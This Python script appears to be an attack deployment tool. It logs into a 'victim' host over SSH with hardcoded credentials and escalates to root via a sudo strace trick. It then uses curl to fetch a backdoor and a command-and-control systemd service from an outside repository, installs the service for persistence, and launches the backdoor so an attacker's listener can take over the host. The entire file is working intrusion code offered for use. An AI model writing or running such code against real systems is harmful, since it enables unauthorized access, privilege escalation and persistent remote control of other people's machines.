import time

import paramiko

import config

# Run this script to setup the payload

TARGET_IP = config.VICTIM_IP
SSH_PORT = 22
SSH_USERNAME = "user"
SSH_PASSWORD = "hill"
REPO_PATH = config.REPO_URL


def send_command(shell_channel, command_bytes, wait_time=1):
    shell_channel.send(command_bytes)
    time.sleep(wait_time)
    if shell_channel.recv_ready():
        shell_channel.recv(65535)


def escalate_privileges(shell_channel):
    send_command(shell_channel, b"sudo /bin/strace -o /dev/null /bin/bash -p\n", 2)
    send_command(shell_channel, b"cd ../../bin\n", 2)


def download_files(shell_channel, repo_path):
    backdoor_link = f"{repo_path}/main/backdoor.py\n"
    shell_channel.send((f"curl -fo backdoor.py {backdoor_link}").encode())
    time.sleep(1)
    print("Backdoor has been downloaded to victim machine")

    config_link = f"{repo_path}/main/config.py\n"
    shell_channel.send((f"curl -O {config_link}").encode())
    time.sleep(1)
    print("Config has been downloaded to victim machine")

    service_link = f"{repo_path}/main/c2.service\n"
    shell_channel.send((f"sudo curl -fsSL -o /etc/systemd/system/c2.service {service_link}").encode())
    print("Downloading service job...")
    time.sleep(1)


def enable_service(shell_channel):
    send_command(shell_channel, b"sudo systemctl daemon-reload\n")
    send_command(shell_channel, b"sudo systemctl enable c2.service\n")


def run_payload(shell_channel):
    time.sleep(2)
    send_command(shell_channel, b"sudo systemctl start c2.service\n")
    time.sleep(1)
    send_command(shell_channel, b"python pwd")
    time.sleep(1)
    send_command(shell_channel, b"python /bin/backdoor.py")
    print("Payload has run, use the listening terminal to access host. ]")
    time.sleep(3)


def setup():
    victim_machine = paramiko.SSHClient()
    victim_machine.set_missing_host_key_policy(paramiko.AutoAddPolicy())

    try:
        victim_machine.connect(TARGET_IP, port=SSH_PORT, username=SSH_USERNAME, password=SSH_PASSWORD)
        shell_channel = victim_machine.invoke_shell()
        print("Connected to host")
        time.sleep(1)

        escalate_privileges(shell_channel)
        download_files(shell_channel, REPO_PATH)
        enable_service(shell_channel)
        run_payload(shell_channel)

    finally:
        shell_channel.close()
        victim_machine.close()


def main():
    setup()


if __name__ == '__main__':
    main()
